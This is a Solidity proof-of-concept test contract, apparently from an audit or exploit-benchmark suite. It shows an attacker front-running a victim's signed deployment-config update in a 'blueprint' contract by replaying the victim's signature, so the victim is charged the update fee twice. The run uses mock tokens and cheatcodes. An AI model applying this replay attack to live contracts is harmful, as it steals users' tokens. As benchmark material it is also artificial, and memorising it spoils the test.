// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_456_L01_r1 is ExhibitHarness {
    uint256 private constant VICTIM_PK = 0xB0B;
    address private victim;
    address private attacker;
    bytes32 private reqId;
    bytes private signature;
    uint256 private victimBalBefore;

    string private constant UPDATED_CONFIG = "updatedConfig";
    string private constant SERVER_URL = "app.crestal.network";

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        attacker = address(0xBAD);

        _setup();
        _sign();
        _register();
        _attack();
        _assertImpact();
    }

    function _setup() private {
        mockToken.mint(victim, 1000e18);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(victim);
        reqId = blueprint.createAgentWithToken(
            projectId,
            "proposal",
            workerAddress,
            "server",
            address(mockToken)
        );
    }

    function _sign() private {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, UPDATED_CONFIG, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        signature = abi.encodePacked(r, s, v);
    }

    function _register() private {
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        victimBalBefore = mockToken.balanceOf(victim);
    }

    function _attack() private {
        // Attacker front-runs the victim's pending signed update.
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken),
            projectId,
            reqId,
            UPDATED_CONFIG,
            signature
        );

        // Victim's original transaction also executes, paying the fee again.
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken),
            projectId,
            reqId,
            UPDATED_CONFIG,
            signature
        );
    }

    function _assertImpact() private {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        uint256 loss = victimBalBefore - mockToken.balanceOf(victim);
        assertEq(loss, 200e18, "replay did not charge twice");
    }
}
